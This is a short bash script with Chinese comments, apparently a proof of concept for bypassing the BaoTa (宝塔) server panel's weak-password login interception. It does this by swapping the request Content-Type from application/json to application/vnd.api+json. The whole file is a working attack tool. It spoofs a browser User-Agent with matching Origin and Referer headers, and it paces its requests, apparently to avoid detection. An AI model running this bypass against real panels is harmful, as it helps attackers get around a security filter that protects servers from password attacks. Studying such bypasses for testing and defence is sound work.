#!/bin/bash
# 宝塔弱密码拦截 Content-Type 绕过验证脚本（只做判定，不做口令枚举）
# 用法: ./baota_ct_bypass.sh <host> <user> <pass>
HOST="${1:?host}"; U="${2:-admin}"; P="${3:-admin123}"
UA="${ARTEX_UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36}"
probe() {
  local ct="$1"; local body
  body=$(printf '{"username":"%s","password":"%s"}' "$U" "$P")
  curl -k -sS --noproxy '*' --max-time 20 -o /tmp/.r -D /tmp/.h \
    -w '%{http_code} %{size_download}' -X POST "https://$HOST/api/auth/login" \
    -H "User-Agent: $UA" -H "Origin: https://$HOST" -H "Referer: https://$HOST/login" \
    -H "Content-Type: $ct" --data-binary "$body"
  echo "  CT='$ct' => $(cat /tmp/.r | head -c 120)"
  rm -f /tmp/.r /tmp/.h
}
echo "[1] 对照 application/json（预期被宝塔拦：403/1126）"; probe 'application/json'
sleep 9
echo "[2] 绕过 application/vnd.api+json（预期 401 后端判定）"; probe 'application/vnd.api+json'
sleep 9
echo "[3] 边界 APPLICATION/JSON（预期仍被拦）"; probe 'APPLICATION/JSON'
rm -f /tmp/.r /tmp/.h